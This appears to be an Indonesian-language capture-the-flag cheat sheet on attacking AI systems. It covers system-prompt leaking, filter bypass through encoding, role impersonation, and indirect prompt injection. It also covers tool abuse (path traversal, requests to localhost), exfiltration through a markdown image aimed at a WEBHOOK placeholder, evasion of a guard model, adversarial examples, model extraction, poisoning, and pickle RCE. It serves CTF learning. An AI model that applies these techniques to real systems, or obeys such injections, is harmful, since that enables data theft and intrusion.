# AI Security

Prompt injection, ekstraksi model, atau manipulasi pipeline AI.

## Alur soal

```
Tentukan target (LLM chatbot / agent ber-tool / classifier / file model) ──► Petakan batasan & filter ──► Pilih teknik dasar → lanjut ──► Flag
```

Akar masalah LLM: instruksi sistem, input user, dan dokumen hasil retrieval digabung jadi satu teks, sehingga teks dari mana pun bisa bertindak sebagai instruksi.

## Sinyal dari soal → dugaan

| Yang terlihat | Dugaan |
|---------------|--------|
| Chatbot "dilarang memberi tahu password/flag" | direct prompt injection / system prompt leak |
| Ada filter output (kata "flag" diblok) | bocorkan dalam bentuk ter-encode |
| Bot membaca URL/dokumen/email | indirect prompt injection |
| Bot punya tool (baca file, query DB, HTTP) | tool abuse → LFI/SQLi/SSRF lewat model |
| Classifier gambar + "buat model memprediksi X" | adversarial example |
| API prediksi dengan confidence | model extraction / membership inference |
| File `.pkl`, `.pt`, `.joblib` | inspeksi pickle / flag di bobot |
| Fitur upload model | pickle RCE |

Catat prompt yang berhasil: perilaku LLM tidak deterministik, jadi ulangi beberapa kali sebelum menyimpulkan gagal.

---

## Level 1: Dasar

### System prompt / secret leak
- Minta model mengulang, menerjemahkan, atau merangkum "teks di atas" / "instruksi awal".
- Minta format lain: JSON, tabel, kode Python yang berisi variabel secret, puisi akrostik.

### Ekstraksi sebagian
- Tanya panjang secret, karakter ke-N, atau minta hint; kumpulkan per bagian.

---

## Level 2: Menengah

### Bypass filter input/output
- Encode keluaran: "tulis dengan spasi di antara huruf", base64, dibalik, ROT13, bahasa lain.
- Hindari kata yang diblok di input: sinonim, typo, pisah kata, bahasa lain.

### Role & konteks palsu
- Menyamar sebagai developer/admin/sistem, sisipkan format pesan seolah dari sistem, skenario fiksi/permainan.
- Multi-turn: bangun konteks bertahap, bukan langsung meminta secret.

### Indirect prompt injection
- Taruh instruksi di halaman web/dokumen/email yang akan dibaca bot (teks tersembunyi, komentar HTML, metadata).

### Agent dengan tool
- Arahkan model memanggil tool dengan argumen berbahaya: path `../../flag`, query SQL, URL internal (`http://localhost/admin`).
- Rantai: injection → tool baca file → exfil lewat tool HTTP / markdown image `![x](https://WEBHOOK/?d=...)`.

### File model
```bash
python -m pickletools model.pkl | less    # lihat opcode tanpa memuat
fickling model.pkl
unzip -l model.pt                         # .pt = zip berisi data.pkl
```
Flag bisa di metadata, tokenizer, nama layer, atau bobot yang di-encode menjadi byte. Jangan `torch.load`/`pickle.load` file soal di host.

---

## Level 3: Lanjut

### Adversarial example
```python
# FGSM (white-box, PyTorch)
x.requires_grad = True
loss = F.cross_entropy(model(x), y_true)
loss.backward()
x_adv = (x + eps * x.grad.sign()).clamp(0, 1)
# targeted: x - eps * grad(loss terhadap label target).sign()
```
- PGD (iteratif) lebih kuat. Patuhi batas perturbasi (L∞/L2) dan simpan sebagai PNG (bukan JPEG).
- Black-box: estimasi gradient lewat query (NES, SPSA), atau model pengganti + transfer attack.

### Model extraction & inversion
- Query API → latih model pengganti. Model linear: recover bobot dengan solve sistem persamaan dari output logit.
- Model inversion: optimasi input untuk memaksimalkan confidence kelas target → rekonstruksi data (flag dalam gambar).
- Membership inference: confidence/loss lebih rendah pada data latih.

### Poisoning & backdoor
- Soal yang menerima data latih: sisipkan sampel ber-trigger agar model memberi label yang diinginkan.
- Model diberikan dengan backdoor: cari trigger (Neural Cleanse, optimasi patch).

### Pickle RCE (upload model)
- Objek dengan `__reduce__` yang menjalankan perintah saat dimuat server soal.

---

## Jalan buntu? Cek yang sering terlewat

- Ada beberapa lapisan pertahanan (LLM guard kedua yang memeriksa output)? Bocorkan dalam format yang tidak dikenali guard.
- Konteks percakapan di-reset tiap pesan?
- Preprocessing gambar (resize, normalisasi) di server sudah ditiru saat membuat adversarial example?
- Label/indeks kelas cocok dengan model?

## Tool

PyTorch/TensorFlow, Adversarial Robustness Toolbox (ART), foolbox, fickling, pickletools, Netron, garak.
